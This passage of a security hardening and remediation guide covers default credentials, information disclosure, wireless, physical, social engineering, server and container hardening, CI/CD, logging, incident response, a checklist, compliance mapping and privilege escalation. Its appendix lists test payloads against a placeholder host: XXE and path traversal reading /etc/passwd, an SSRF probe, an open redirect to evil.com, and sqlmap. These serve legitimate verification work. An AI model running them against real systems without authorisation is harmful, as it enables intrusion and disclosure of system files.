ALTER USER 'root'@'localhost' IDENTIFIED BY '<strong-password>';
DELETE FROM mysql.user WHERE User='';  # remove anonymous users
DROP DATABASE IF EXISTS test;
FLUSH PRIVILEGES;

# Change default service credentials immediately — document in password manager
# Services to check: Grafana (admin/admin), Jenkins (admin/password from /var/jenkins_home/secrets/initialAdminPassword),
# RabbitMQ (guest/guest), Elasticsearch (no auth by default — add .security module)

# Elasticsearch — enable security
# elasticsearch.yml
xpack.security.enabled: true
# Then: bin/elasticsearch-setup-passwords interactive
```

---

## 33. Information Disclosure

### Remediation
```python
# Python / Flask — suppress detailed errors in production
app.config['DEBUG'] = False
app.config['PROPAGATE_EXCEPTIONS'] = False

@app.errorhandler(500)
def internal_error(error):
    # Log the full error internally
    app.logger.error(f"500 error: {error}", exc_info=True)
    # Return generic message to user
    return jsonify({'error': 'An internal error occurred'}), 500

@app.errorhandler(404)
def not_found(error):
    return jsonify({'error': 'Not found'}), 404
```

```nginx
# Nginx — suppress version information
server_tokens off;
# Add to http block in nginx.conf

# Remove X-Powered-By headers
proxy_hide_header X-Powered-By;
```

```javascript
// Express — remove X-Powered-By
app.disable('x-powered-by');
// Or use helmet:
app.use(helmet.hidePoweredBy());
```

---

# PART FOUR — WIRELESS & PHYSICAL

---

## 34. Public WiFi / Rogue Access Point

### What it is
Attackers deploy access points with the same SSID as legitimate networks (evil twin attacks) or exploit traffic on unencrypted public networks. Corporate devices connecting to rogue APs expose all unencrypted traffic.

### Remediation
```bash
# Mandatory VPN enforcement — all traffic through VPN tunnel
# WireGuard VPN configuration for corporate devices
[Interface]
PrivateKey = <device_private_key>
Address = 10.8.0.2/32
DNS = 10.8.0.1

[Peer]
PublicKey = <server_public_key>
Endpoint = vpn.company.com:51820
AllowedIPs = 0.0.0.0/0  # route ALL traffic through VPN (no split tunneling)
PersistentKeepalive = 25

# MDM policy — block internet access if VPN is not connected (VPN Kill Switch)
# macOS: Network Extension framework, "Enforce VPN" configuration profile
# Windows: AlwaysOn VPN via Windows Settings or MDM (Intune)
```

**802.1X for corporate WiFi:**
```
# WPA3-Enterprise with 802.1X — every device authenticates with certificate
# RADIUS server (FreeRADIUS): /etc/freeradius/3.0/users
# Corporate AP: Authentication: WPA3-Enterprise, RADIUS server: 10.0.1.5:1812
# Client certificates issued via internal CA — no password phishing possible
```

---

## 35. RFID Cloning (125kHz / 13.56MHz)

### What it is
125kHz cards (EM4100, HID Prox) transmit credential data with no encryption. Any reader — including the Proxmark3 — can read and clone them. 13.56MHz MIFARE Classic uses broken CRYPTO1 — clone attack takes seconds.

### Remediation

**Migrate to secure card technology:**
```
RFID Security Hierarchy (worst to best):
1. 125kHz EM4100/HID Prox — NO security — migrate immediately
2. MIFARE Classic — broken CRYPTO1 — migrate
3. MIFARE DESFire EV1/EV2 — AES-128, mutual authentication — acceptable
4. HID SEOS — PKI-based, mutual auth, tamper-evident — recommended
5. Mobile credential (BLE/NFC with PKI) — highest security

Migration procedure:
1. Audit: inventory all readers — identify 125kHz reader models
2. Replace: swap readers to multi-technology (supports old + new during transition)
3. Issue: provision new DESFire/SEOS cards to all staff
4. Cutover: disable 125kHz enrollment on the access system
5. Verify: test that old 125kHz clone attempts are rejected
```

**Reader placement to minimize skimming risk:**
```
- Mount readers flush to walls (prevents inserting skimmer behind)
- Install tamper-alert on reader backing (trigger alert if reader is removed)
- Position cameras to cover all reader locations
- Audit entry logs for anomalies (same card, multiple rapid reads)
```

---

## 36. NFC Vulnerabilities

### Remediation
```
Secure Element (SE) for sensitive NFC operations:
- Credentials stored in Secure Element (hardware-isolated from main processor)
- Payment cards: EMV contactless — uses cryptographic nonce per transaction (replay-proof)
- Access cards: ensure mutual authentication (reader authenticates card AND card authenticates reader)

NFC relay attack mitigation:
- Distance bounding protocol: measure round-trip time to limit relay distance
- Application layer: include device-bound nonce in authentication exchange
- Physical: use RFID-blocking wallets/cardholders for stored cards when not in use
- Tap-to-pay: only enable NFC when in use — disable by default in MDM policy
```

---

## 37. Bluetooth Vulnerabilities

### Remediation
```bash
# Disable Bluetooth when not in use (MDM policy enforcement)
# Linux:
rfkill block bluetooth

# macOS:
defaults write /Library/Preferences/com.apple.Bluetooth.plist ControllerPowerState -int 0

# Use Secure Simple Pairing with Numeric Comparison or Passkey Entry
# Avoid "Just Works" pairing for sensitive devices

# MAC address randomization — enable on all client devices
# Linux NetworkManager:
nmcli connection modify <conn> wifi.cloned-mac-address random

# Windows: Settings > Network & Internet > WiFi > Random hardware addresses

# Firmware updates — patch BLESA, BIAS, SweynTooth, and related Bluetooth stack vulnerabilities
apt update && apt upgrade bluetooth bluez  # Linux
# Mobile: keep iOS and Android fully updated
```

---

## 38. Physical Access Controls

### Remediation
```
Tailgating prevention:
1. Mantrap / airlock entry: two-door interlock — second door won't open until first is closed and authenticated
2. Turnstiles: physical barrier at entry — cannot be tailgated through
3. Guard + visitor log: all visitors escorted; receptionist challenges unfamiliar faces
4. Video AI: camera-based occupancy counting — alert if 2+ people enter on 1 badge swipe

Clean desk policy:
- No documents, keys, access cards, or device unlocked when unattended
- Shred everything: crosscut shredder for all paper waste
- Screen lock: auto-lock after 2 minutes, enforced via MDM/GPO:
  # Windows GPO: Computer Configuration > Windows Settings > Security Settings
  # > Account Policies > Lock out workstation after 2 minutes inactivity

Camera placement audit:
- All entry/exit points covered with no blind spots
- Server rooms: all doors + internal rack rows covered
- Retention: minimum 90 days, stored off-site or tamper-evident NAS
- Test: walk every entrance — verify no position where face is not visible to a camera
```

---

# PART FIVE — SOCIAL ENGINEERING

---

## 39. Phishing

### Remediation
```bash
# Email authentication — prevents domain spoofing
# 1. SPF: authorize sending servers
dig TXT yourdomain.com  # check existing
# Add: v=spf1 include:_spf.google.com -all  (hard fail on -all)

# 2. DKIM: sign outgoing mail (see section 30 for key generation)

# 3. DMARC with strict policy
# _dmarc.yourdomain.com TXT "v=DMARC1; p=reject; rua=mailto:dmarc-reports@yourdomain.com"
# Start with p=none, move to p=quarantine, then p=reject after validating all legitimate senders

# Email gateway — mark external email
# Exchange/O365: mail flow rule adds banner "[EXTERNAL]" to subject on inbound
# G Suite: use compliance rules to add header/banner

# URL scanning
# Deploy: ProofPoint, Mimecast, or Microsoft Defender for Office 365
# Enable: Safe Links (O365) — rewrites URLs and scans at click time
```

**MFA on all accounts — this is the kill shot against phishing:**
```
Priority order:
1. Hardware key (FIDO2/YubiKey) — phishing-proof, no OTP can be relayed
2. Authenticator app TOTP — much better than SMS
3. SMS OTP — vulnerable to SIM swap but better than nothing
```

---

## 40. Vishing

### Remediation
```
Callback protocol — standard procedure for any inbound request involving access:
1. Caller asks for action (password reset, system access, wire transfer)
2. Do not act on the inbound call
3. Hang up
4. Look up the caller's number from an official source (company directory, publicly listed number)
5. Call back on that number and verify the request
6. If the request cannot be verified — escalate to security team

High-risk action verification (transfers >$500, admin access grants, password resets):
- Require two-person approval: requester + supervisor confirmation via separate channel
- Out-of-band confirmation: if request came via phone, confirm via email; if email, confirm via phone
- Time delay: 30-minute cooling period before executing unusual requests
```

---

## 41. Pretexting

### Remediation
```
Verification procedures:
1. Staff identity: badge + employee ID number from HR system — not from the caller
2. Visitors: pre-registered in visitor management system, escorted at all times
3. Maintenance/contractors: verified against scheduled work order, company ID checked
4. "IT support" callers: IT never initiates password reset requests — user must submit ticket
5. Executive requests: "CEO fraud" / BEC — financial transfers ALWAYS require voice verification
   from a known number, regardless of email authority

Awareness training program:
- Quarterly training: real phishing/vishing scenarios, debrief
- Simulated attacks: track who complies; remedial training for those who fall
- No-blame reporting: employees must feel safe to report suspicious contacts
- Clear escalation: one number/channel for "I think I'm being socially engineered right now"
```

---

## 42. USB / Drop Attacks

### Remediation
```bash
# Windows — disable AutoRun/AutoPlay via GPO
# Computer Configuration > Administrative Templates > Windows Components > AutoPlay Policies
# "Turn off AutoPlay" → Enabled, All Drives

# Registry fix:
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\IniFileMapping\Autorun.inf" /v "" /d "@SYS:DoesNotExist" /f

# Linux — disable USB storage module
echo "blacklist usb-storage" >> /etc/modprobe.d/blacklist.conf
# Or: udev rule to block USB mass storage:
echo 'SUBSYSTEM=="block", ACTION=="add", ATTRS{removable}=="1", RUN="/bin/sh -c \"echo 0 > /sys/block/%k/device/delete\""' > /etc/udev/rules.d/99-usb-block.rules

# Endpoint DLP — prevent data exfiltration AND block unknown USB devices
# CrowdStrike Falcon, Carbon Black, or Microsoft Defender for Endpoint:
# Policy: block all removable media except allowlisted device IDs
# Audit: log all USB insertion events

# Physical controls
# USB port blockers (physical plastic locks): Lindy USB port locks (Cat. No. 40450)
# Cable management panels to prevent easy USB access to servers
```

---

# PART SIX — ADVANCED

---

## 43. Server Hardening

### CIS Benchmark — Linux (Ubuntu/Debian)
```bash
# 1. Remove unnecessary packages
apt purge telnet ftp rsh-client rsh-server nis talk talkd xinetd

# 2. SSH hardening
cat >> /etc/ssh/sshd_config << 'EOF'
Protocol 2
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
AllowUsers deploy admin
MaxAuthTries 3
ClientAliveInterval 300
ClientAliveCountMax 2
X11Forwarding no
AllowAgentForwarding no
EOF
systemctl restart sshd

# 3. Disable unused filesystems
cat >> /etc/modprobe.d/blacklist.conf << 'EOF'
install cramfs /bin/true
install freevxfs /bin/true
install jffs2 /bin/true
install hfs /bin/true
install hfsplus /bin/true
install squashfs /bin/true
install udf /bin/true
install usb-storage /bin/true
EOF

# 4. Kernel hardening — sysctl
cat > /etc/sysctl.d/99-hardening.conf << 'EOF'
net.ipv4.ip_forward = 0
net.ipv4.conf.all.send_redirects = 0
net.ipv4.conf.default.send_redirects = 0
net.ipv4.conf.all.accept_redirects = 0
net.ipv4.conf.all.log_martians = 1
net.ipv4.tcp_syncookies = 1
kernel.randomize_va_space = 2
kernel.dmesg_restrict = 1
fs.suid_dumpable = 0
EOF
sysctl -p /etc/sysctl.d/99-hardening.conf

# 5. AppArmor / SELinux
apt install apparmor apparmor-utils
aa-enforce /etc/apparmor.d/*
systemctl enable apparmor

# 6. Automatic security updates
apt install unattended-upgrades
dpkg-reconfigure --priority=low unattended-upgrades

# 7. Audit with Lynis
apt install lynis
lynis audit system  # review output for remaining hardening actions
```

---

## 44. Container Security

### Remediation
```dockerfile
# Dockerfile best practices
# Run as non-root user
FROM python:3.12-slim
RUN useradd --create-home appuser
WORKDIR /home/appuser
COPY --chown=appuser:appuser . .
USER appuser  # never run as root

# Read-only filesystem
# In docker-compose.yml:
# read_only: true
# tmpfs:
#   - /tmp
#   - /run
```

```yaml
# docker-compose.yml — security settings
services:
  app:
    image: myapp:latest
    read_only: true
    tmpfs:
      - /tmp
      - /run
    security_opt:
      - no-new-privileges:true
      - seccomp:./seccomp-profile.json
    cap_drop:
      - ALL
    cap_add:
      - NET_BIND_SERVICE  # only add what's actually needed
    user: "1000:1000"
```

```bash
# Generate a seccomp profile with docker's default as base
# Default profile blocks ~44 dangerous syscalls already
# Custom: use tracee or sysdig to record syscalls, then restrict to only those

# Rootless Docker
dockerd-rootless-setuptool.sh install
export DOCKER_HOST=unix:///run/user/1000/docker.sock

# Scan images for vulnerabilities
trivy image myapp:latest
grype myapp:latest

# Image signing
cosign sign --key cosign.key myapp:latest
cosign verify --key cosign.pub myapp:latest
```

### Container Escape Prevention

The two most common container escape vectors are **privileged containers** and **exposed Docker socket**. Both give the attacker the host filesystem.

```bash
# Audit running containers for dangerous flags
docker inspect $(docker ps -q) | python3 -m json.tool | grep -E '"Privileged": true|docker.sock'
# Any "Privileged": true is an immediate finding
# Any docker.sock bind-mount inside a container is an immediate finding
```

```yaml
# NEVER do this:
services:
  app:
    privileged: true          # full device access = host escape
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock  # docker socket = host escape

# DO this instead:
services:
  app:
    read_only: true
    security_opt:
      - no-new-privileges:true
    cap_drop:
      - ALL
    # If the app needs to manage containers: use a dedicated container management API,
    # not by exposing the socket. Or use rootless Docker + user namespace isolation.
```

```bash
# If the Docker daemon needs to be accessible remotely, use TLS — NEVER bind without TLS:
# BAD (anyone on the network has root on the host):
dockerd -H tcp://0.0.0.0:2375

# GOOD (mTLS only):
dockerd --tlsverify --tlscacert=ca.pem --tlscert=server-cert.pem \
        --tlskey=server-key.pem -H tcp://0.0.0.0:2376

# Or better: use SSH transport instead of TCP:
# DOCKER_HOST=ssh://user@host docker ps
```

```bash
# Verify no privileged containers on a host:
docker ps --quiet | xargs docker inspect --format '{{ .Name }} Privileged={{ .HostConfig.Privileged }}'
# All should show Privileged=false

# Verify no docker socket mounts:
docker ps --quiet | xargs docker inspect --format '{{ .Name }} Mounts={{ .HostConfig.Binds }}'
# None should contain docker.sock
```

---

## 45. CI/CD Pipeline Security

### Remediation
```yaml
# GitHub Actions — secure workflow
name: Deploy
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      contents: read        # least privilege
      id-token: write       # for OIDC, not long-lived secrets
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false  # don't store git credentials

      - name: Configure AWS via OIDC (no long-lived credentials)
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789:role/github-deploy
          aws-region: ap-southeast-2
```

```bash
# Secret scanning in pipeline
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/Yelp/detect-secrets
    rev: v1.4.0
    hooks:
      - id: detect-secrets
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.18.0
    hooks:
      - id: gitleaks

# Install pre-commit hooks
pip install pre-commit
pre-commit install  # hooks run before every commit

# Dependency security in CI
- name: Security audit
  run: |
    pip audit
    npm audit --audit-level=high
    trivy fs .
```

```bash
# Signed commits — verify identity of committers
git config --global commit.gpgsign true
git config --global user.signingkey <GPG_KEY_ID>

# Enforce on GitHub: branch protection → "Require signed commits"

# Branch protection rules (GitHub CLI):
gh api repos/OWNER/REPO/branches/main/protection \
  --method PUT \
  --input - << 'EOF'
{
  "required_status_checks": {"strict": true, "contexts": ["ci/test"]},
  "enforce_admins": true,
  "required_pull_request_reviews": {"required_approving_review_count": 1},
  "restrictions": null,
  "required_signed_commits": true
}
EOF
```

---

## 46. Logging and Monitoring

### Remediation
```bash
# Centralized logging — forward to SIEM
# rsyslog forwarding to remote syslog / SIEM
cat >> /etc/rsyslog.conf << 'EOF'
*.* @@siem.internal:514  # TCP syslog
EOF
systemctl restart rsyslog

# Application logging — structured JSON (easy SIEM parsing)
```

```python
# Python — structured logging
import logging, json

class JSONFormatter(logging.Formatter):
    def format(self, record):
        return json.dumps({
            'time': self.formatTime(record),
            'level': record.levelname,
            'logger': record.name,
            'message': record.getMessage(),
            'request_id': getattr(record, 'request_id', None)
        })

# Log security events explicitly
def log_security_event(event_type, user_id, detail, ip_address):
    security_logger.warning(json.dumps({
        'event': event_type,   # 'login_failure', 'idor_attempt', 'brute_force'
        'user_id': user_id,
        'detail': detail,
        'ip': ip_address,
        'timestamp': datetime.utcnow().isoformat()
    }))
```

```bash
# Fail2ban — autoblock IPs on repeated failures
apt install fail2ban

# /etc/fail2ban/jail.local
[nginx-http-auth]
enabled = true
maxretry = 5
bantime = 3600

[app-login]
enabled = true
port = https
filter = app-login
logpath = /var/log/app/security.log
maxretry = 10
bantime = 900
findtime = 300

# Alert rules — detect attack patterns
# Splunk SPL example:
# index=app sourcetype=security_event event=login_failure
# | stats count by ip_address
# | where count > 20
# | eval alert="Brute force suspected"
```

**Log retention:**
```bash
# Logrotate — retain security logs 1 year minimum
cat > /etc/logrotate.d/app-security << 'EOF'
/var/log/app/security.log {
    daily
    rotate 365
    compress
    delaycompress
    missingok
    notifempty
    create 0640 www-data adm
}
EOF
```

---

## 47. Incident Response

### 5-Step IR Procedure

**Step 1: CONTAIN**
```bash
# Immediately isolate the affected system(s)
# Block outbound traffic from compromised host
iptables -I OUTPUT -j DROP

# AWS: modify security group to deny all outbound
aws ec2 revoke-security-group-egress --group-id sg-XXXXX \
  --ip-permissions '[{"IpProtocol":"-1","IpRanges":[{"CidrIp":"0.0.0.0/0"}]}]'

# Take a memory snapshot before rebooting (evidence preservation)
sudo avml /tmp/memory.lime
sudo dd if=/dev/mem of=/tmp/memory.raw bs=1M 2>/dev/null

# Do NOT power off — memory forensics requires live image
# Do NOT reboot until memory is captured
```

**Step 2: ERADICATE**
```bash
# Identify the root cause
# Check auth logs
grep "Accepted" /var/log/auth.log | tail -50
grep "Failed" /var/log/auth.log | tail -50

# Check for persistence mechanisms
crontab -l -u www-data
ls -la /etc/cron.*
find / -name "*.php" -newer /var/log/dpkg.log -type f 2>/dev/null  # new PHP files
find / -perm -4000 -type f 2>/dev/null  # SUID files
ss -tulnp  # check for unexpected listeners

# Remove backdoors, webshells, malicious cron entries
# Verify file integrity against known-good baseline
aide --check  # if AIDE was installed pre-incident
```

**Step 3: RECOVER**
```bash
# Restore from clean, verified backup
# Verify backup integrity before restore
sha256sum backup.tar.gz  # compare against stored checksum

# Rebuild from infrastructure-as-code where possible
terraform apply  # provision clean instance

# Rotate ALL credentials — tokens, API keys, database passwords, SSH keys
# Assume all credentials on the compromised host are burned

# Re-enable services incrementally with monitoring
# Monitor closely for 48-72h post-recovery
```

**Step 4: DOCUMENT**
```
Incident report must capture:
- Timeline: first indicator of compromise → detection → containment → recovery
- Attack vector: how did the attacker get in?
- Scope: what systems / data were accessed?
- Indicators of Compromise (IOCs): IP addresses, file hashes, domains, C2 callbacks
- Evidence chain: all forensic evidence preserved and documented
- Affected data: was PII / regulated data accessed? (triggers notification obligations)
- Regulatory: GDPR 72-hour notification if EU personal data was breached
             PCI-DSS: notify card brands and acquiring bank within 24h
```

**Step 5: IMPROVE**
```
Post-incident review (within 2 weeks):
1. Root cause analysis: 5 Whys — trace back to fundamental process/control failure
2. Detection gap: why was this not detected sooner? Add detection for this attack pattern
3. Control gaps: what control failed? Which compensating control should have caught it?
4. Update runbooks: document what worked and what didn't in this incident
5. Tabletop exercise: 3 months post-incident, run a simulated version to test improvements
6. Track metrics: mean time to detect (MTTD), mean time to respond (MTTR)
```

---

# APPENDICES

---

## Appendix A — Quick Reference Tool Commands

```bash
# SCANNING
# Full service scan
nmap -sV -sC -p- --open -T4 target.com -oA nmap_output

# Web vulnerability scan
nikto -h https://target.com -output nikto_report.txt

# SSL/TLS check
testssl.sh --severity HIGH https://target.com
sslyze --regular target.com

# Directory enumeration
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt -x php,html,js

# SQL injection
sqlmap -u "https://target.com/item?id=1" --batch --level=3 --risk=2 --dbs

# XSS
dalfox url "https://target.com/search?q=test"

# Subdomain enumeration
subfinder -d target.com | httprobe

# DNS
dig TXT target.com  # SPF/DMARC/DKIM
dig CAA target.com  # CAA records

# VERIFICATION
# Security headers
curl -I https://target.com | grep -E "Strict-Transport|X-Frame|Content-Security|X-Content"

# Open redirect test
curl -IL "https://target.com/login?next=https://evil.com" | grep Location

# SSRF test (internal)
curl "https://target.com/fetch?url=http://127.0.0.1"

# XXE test
curl -X POST https://target.com/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'

# Path traversal
curl "https://target.com/download?file=../../../etc/passwd"

# CSRF check (POST without token)
curl -X POST https://target.com/change-email -d "email=test@test.com" \
  -H "Cookie: session=VALID_COOKIE"

# Container security scan
trivy image myapp:latest
docker bench-security  # CIS Docker benchmark
```

---

## Appendix B — Remediation Checklist

```
WEB APPLICATION
[ ] SQL Injection: parameterized queries on all DB operations
[ ] XSS: output encoding + CSP header deployed
[ ] CSRF: CSRF tokens or SameSite=Strict cookies
[ ] Authentication: bcrypt/argon2 password hashing, cost factor 12+
[ ] JWT: algorithm explicitly specified, weak secrets replaced, expiry enforced
[ ] IDOR: server-side authorization on every object access
[ ] Path traversal: path canonicalization + allowlist, autoindex off
[ ] SSRF: URL allowlist, private IP ranges blocked, IMDSv2 enforced (AWS)
[ ] XXE: external entities disabled in all XML parsers
[ ] SSTI: user input never concatenated into template strings
[ ] Command injection: shell=False / execFile, input validation
[ ] Deserialization: pickle/unserialize not used on untrusted data
[ ] Open redirect: allowlist validation on redirect parameters
[ ] Business logic: server-side price/quantity validation, no client-trust
[ ] Race conditions: SELECT FOR UPDATE or atomic DB operations
[ ] Second-order: parameterization and encoding at USE, not just storage
[ ] Supply chain: dependencies pinned with hashes, audited in CI
[ ] GraphQL: introspection off, depth limit 5, complexity limit set
[ ] WebSocket: authenticated on connection, origin validated, messages validated
[ ] HTTP smuggling: explicit HTTP/1.1 config, TE/CL normalization

AUTHENTICATION & SESSION
[ ] Session fixation: session ID regenerated on login
[ ] Session cookies: Secure, HttpOnly, SameSite=Strict
[ ] Brute force: rate limiting on auth endpoints (5/min, 20/hr)
[ ] Account lockout: 10 failed attempts → 15-minute lock
[ ] MFA: TOTP or hardware key on all accounts
[ ] Password reset: time-limited (15 min), one-time, HMAC-signed tokens
[ ] OAuth: PKCE implemented, state parameter verified
[ ] API keys: in environment variables, not committed, rotated every 90 days

INFRASTRUCTURE & NETWORK
[ ] TLS: 1.2/1.3 only, strong cipher suite, HSTS with preload
[ ] Security headers: all 6 headers deployed on every response
[ ] Sensitive files: .env, .git, *.sql blocked at nginx/apache
[ ] Admin interfaces: IP allowlisted or VPN-only
[ ] DNS: SPF (hard fail), DKIM, DMARC (p=reject), CAA records
[ ] Firewall: default deny inbound, only required ports open
[ ] Default credentials: changed on all services immediately post-install
[ ] Error handling: generic errors to user, detailed errors to logs only

WIRELESS & PHYSICAL
[ ] VPN: mandatory on all corporate devices, kill switch enabled
[ ] RFID: 125kHz and MIFARE Classic migrated to DESFire/SEOS
[ ] Bluetooth: disabled when not in use, no "Just Works" pairing
[ ] Entry controls: tailgating prevention, all entries camera-covered
[ ] Clean desk: enforced policy, auto-lock 2 minutes, crosscut shredding

SOCIAL ENGINEERING
[ ] Email: SPF -all, DKIM, DMARC p=reject, external email banner
[ ] MFA: deployed on all accounts — hardware key preferred
[ ] Vishing: callback protocol documented and trained
[ ] Awareness: quarterly training, simulated attacks, no-blame reporting
[ ] USB: AutoRun disabled, endpoint DLP deployed, ports locked

ADVANCED
[ ] Server: CIS benchmark applied, SSH key-only, unnecessary services removed
[ ] Containers: non-root user, read-only filesystem, seccomp profile, cap_drop ALL
[ ] CI/CD: no secrets in code, OIDC instead of long-lived credentials, signed commits
[ ] Logging: security events logged in structured JSON, forwarded to SIEM, 365-day retention
[ ] IR plan: written, tested, contacts documented, tabletop in last 12 months
```

---

## Appendix C — Compliance Mapping

| Section | Vulnerability Class | OWASP Top 10 (2021) | PCI-DSS v4 | NIST 800-53 |
|---|---|---|---|---|
| 1 | SQL Injection | A03 Injection | 6.2.4, 6.3.2 | SI-10, SA-11 |
| 2 | XSS | A03 Injection | 6.2.4 | SI-10 |
| 3 | CSRF | A01 Broken Access Control | 6.2.4 | SC-23 |
| 4 | Authentication Weaknesses | A07 Identification & Auth | 8.2, 8.3 | IA-5 |
| 5 | JWT Vulnerabilities | A02 Cryptographic Failures | 6.2.4, 8.6 | SC-28, IA-5 |
| 6 | IDOR | A01 Broken Access Control | 6.2.4, 7.1 | AC-3, AC-4 |
| 7 | Path Traversal | A01 Broken Access Control | 6.2.4 | SI-10 |
| 8 | SSRF | A10 SSRF | 6.2.4 | SC-7 |
| 9 | XXE | A05 Security Misconfiguration | 6.2.4 | SI-10 |
| 10 | SSTI | A03 Injection | 6.2.4 | SI-10 |
| 11 | Command Injection | A03 Injection | 6.2.4 | SI-10 |
| 12 | Deserialization | A08 Software & Data Integrity | 6.2.4 | SI-7 |
| 13 | Open Redirect | A01 Broken Access Control | 6.2.4 | SI-10 |
| 14-15 | Business Logic / Race Conditions | A04 Insecure Design | 6.2.4 | AC-3 |
| 17 | Supply Chain | A06 Vulnerable Components | 6.2.4, 6.3.3 | SA-12, SR-3 |
| 18-20 | GraphQL / WebSocket / Smuggling | A05 Misconfiguration | 6.2.4 | SI-10, CM-6 |
| 21-25 | Authentication & Session | A07 Identification & Auth | 8.1-8.7 | IA-2, IA-5, SC-23 |
| 26 | SSL/TLS | A02 Cryptographic Failures | 4.2 (TLS 1.2+) | SC-8, SC-28 |
| 27 | HTTP Security Headers | A05 Misconfiguration | 6.2.4 | SC-8 |
| 28-29 | Exposed Files / Admin | A05 Misconfiguration | 6.3.2, 7.1 | CM-6, AC-3 |
| 30 | DNS Security | — | 6.3.3 | SC-20, SC-21 |
| 31 | Open Ports | A05 Misconfiguration | 1.3 (firewall) | CM-7, SC-7 |
| 32 | Default Credentials | A07 Identification & Auth | 8.2.3 | IA-5 |
| 33 | Information Disclosure | A05 Misconfiguration | 6.2.4 | SI-12 |
| 34-38 | Wireless & Physical | — | 9 (physical security) | PE series, MP-5 |
| 39-42 | Social Engineering | — | 12.6 (awareness) | AT-2, AT-3 |
| 43 | Server Hardening | A05 Misconfiguration | 2.2 (hardening) | CM-6, CM-7 |
| 44 | Container Security | A05 Misconfiguration | 6.2.4, 2.2 | CM-6, CM-7 |
| 45 | CI/CD Security | A08 Software & Data Integrity | 6.2.1, 6.2.2 | SA-11, SR-4 |
| 46 | Logging & Monitoring | A09 Logging & Monitoring | 10 (logging) | AU-2, AU-12, SI-4 |
| 47 | Incident Response | — | 12.10 (IR plan) | IR-4, IR-5, IR-8 |

---

# PART SEVEN — INFRASTRUCTURE & SYSTEM ATTACKS

---

## 48. Privilege Escalation Prevention

### What it is
An attacker with low-privilege access (e.g. a web shell running as `www-data`) escalates to root or SYSTEM through misconfigurations, vulnerable SUID binaries, kernel exploits, or insecure service permissions.

### Impact
Low-privilege compromise becomes full system compromise. All data, credentials, and system functions are accessible.

### Detection
```bash
# Linux: find SUID binaries (commonly exploited)
find / -perm -4000 -type f 2>/dev/null

# Linux: world-writable files/dirs
find / -writable -type d 2>/dev/null | grep -v proc

# Linux: sudo rights of current user
sudo -l

# Linux: cron jobs running as root
cat /etc/crontab && ls -la /etc/cron*

# Linux: check running services for weak permissions
ps aux | grep root
ls -la /etc/init.d/ /etc/systemd/system/

# Windows: check for unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

# Windows: check AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Windows: weak service permissions
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
```

### Remediation — Linux

**SUID binary audit:**
```bash
# Remove unnecessary SUID bits
chmod u-s /path/to/binary

# Canonical list of binaries that legitimately need SUID:
# /usr/bin/passwd, /usr/bin/sudo, /bin/su, /usr/bin/newgrp
# Remove SUID from everything else that doesn't explicitly need it
```

**Sudo hardening:**
```bash
# /etc/sudoers — restrict to specific commands only
# BAD:
www-data ALL=(ALL) NOPASSWD: ALL
# GOOD:
www-data ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart nginx
# Use visudo to edit — never edit /etc/sudoers directly
visudo
```

**Cron job security:**
```bash
# All cron scripts must be owned by root and not world-writable
chown root:root /etc/cron.d/*
chmod 600 /etc/cron.d/*
# Never reference relative paths in cron scripts — always absolute paths
```

**Kernel: apply patches promptly**
```bash
apt update && apt upgrade -y   # Debian/Ubuntu
yum update -y                  # RHEL/CentOS
# Enable automatic security updates:
apt install unattended-upgrades
dpkg-reconfigure unattended-upgrades
```

**File permissions baseline:**
```bash
# Sensitive files
chmod 600 /etc/shadow
chmod 644 /etc/passwd
chmod 600 /etc/sudoers
# Remove world-writable on directories outside /tmp
find / -writable -type d -not -path "/proc/*" -not -path "/tmp/*" -exec chmod o-w {} \;
```

**Remediation — Windows**

**Unquoted service path fix:**
```powershell
# Find the service with unquoted path
Get-WmiObject Win32_Service | Where-Object {$_.PathName -notmatch '"' -and $_.PathName -match ' '}
# Fix: wrap the path in quotes in the registry
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\ServiceName" -Name "ImagePath" -Value '"C:\Program Files\Service\service.exe"'
```

**AlwaysInstallElevated: disable**
```powershell
Remove-ItemProperty -Path "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name "AlwaysInstallElevated" -ErrorAction SilentlyContinue
Remove-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name "AlwaysInstallElevated" -ErrorAction SilentlyContinue
```

**Service permissions: apply principle of least privilege**
```powershell
# Use sc.exe to restrict service permissions
sc sdset ServiceName "D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)"
```

**UAC: ensure it's set to "Always notify"**
```powershell
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ConsentPromptBehaviorAdmin" -Value 2
```

### Verification
```bash
# Linux: SUID binaries reduced to whitelist
find / -perm -4000 -type f 2>/dev/null | sort > /tmp/suid_after.txt
# diff /tmp/suid_before.txt /tmp/suid_after.txt — should show only removals

# Test: confirm escalation paths are closed
# sudo -l as low-priv user — should show only permitted commands
# Attempt to write to /etc/passwd — should be permission denied
```

### Tools
- **LinPEAS/WinPEAS** — automated privilege escalation enumeration
- **GTFOBins** — reference for SUID/sudo binary exploitation
- **accesschk.exe** — Windows service permission audit (Sysinternals)
- **Seatbelt** — Windows security misconfiguration checker

---

## 49. Active Directory Hardening

### What it is
